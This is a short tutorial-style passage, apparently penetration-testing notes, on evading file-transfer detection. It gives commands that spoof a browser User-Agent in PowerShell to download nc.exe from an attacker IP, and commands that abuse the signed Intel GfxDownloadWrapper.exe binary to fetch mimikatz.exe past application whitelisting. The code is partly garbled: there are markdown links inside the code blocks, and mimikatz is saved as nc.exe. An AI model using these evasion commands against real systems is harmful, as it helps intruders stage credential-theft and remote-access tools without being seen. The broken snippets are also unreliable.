## Evading File Transfer Detection

### 1. Spoofing HTTP User-Agent Strings in PowerShell

* **Why Change the User-Agent?** Defenders frequently block or alert on default command-line User-Agent strings such as `WindowsPowerShell/5.1`.
* **Built-in Browser Profiles (`PSUserAgent`):** PowerShell's `[Microsoft.PowerShell.Commands.PSUserAgent]` class includes built-in properties to emulate standard web browsers (`InternetExplorer`, `FireFox`, `Chrome`, `Opera`, and `Safari`). Passing `-UserAgent` to `Invoke-WebRequest` makes outbound HTTP requests blend in with normal browser traffic.

* **Working Examples (Windows PowerShell):**

  **List All Built-in PowerShell User-Agent Strings:**

  ```powershell
  [Microsoft.PowerShell.Commands.PSUserAgent].GetProperties() | Select-Object Name,@{label="User Agent";Expression={[Microsoft.PowerShell.Commands.PSUserAgent]::$($_.Name)}} | fl
  ```

  **Download a File Using the Chrome User-Agent:**

  ```powershell
  $UserAgent = [Microsoft.PowerShell.Commands.PSUserAgent]::Chrome
  Invoke-WebRequest [http://10.10.10.32/nc.exe](http://10.10.10.32/nc.exe) -UserAgent $UserAgent -OutFile "C:\Users\Public\nc.exe"
  ```

  **Observed Server Header (`nc -lvnp 80`):**

  ```http
  GET /nc.exe HTTP/1.1
  User-Agent: Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) AppleWebKit/534.6 (KHTML, Like Gecko) Chrome/7.0.500.0 Safari/534.6
  Host: 10.10.10.32
  Connection: Keep-Alive
  ```

---

### 2. Leveraging Misplaced Trust Binaries (LOLBins & GTFOBins)

* **Bypassing Application Whitelisting:** When PowerShell, `certutil.exe`, or Netcat are blocked by application whitelisting or monitored via command-line logging, signed third-party or OS binaries with legitimate download capabilities ("misplaced trust binaries") can be abused instead.
* **Intel Graphics Driver Example (`GfxDownloadWrapper.exe`):** Installed alongside Intel Graphics drivers on Windows 10 systems to periodically fetch configuration files, `GfxDownloadWrapper.exe` accepts a remote URL and a local destination path to download arbitrary files while typically remaining permitted by application whitelisting rules.
* **LOLBAS & GTFOBins Reference:** Always check the **LOLBAS** project (for Windows) and **GTFOBins** (for Linux, listing nearly 40 file transfer binaries) to identify lesser-known native binaries present on the target environment.

* **Working Example (Windows CMD / PowerShell):**

  ```powershell
  GfxDownloadWrapper.exe "[http://10.10.10.132/mimikatz.exe](http://10.10.10.132/mimikatz.exe)" "C:\Temp\nc.exe"
  ```
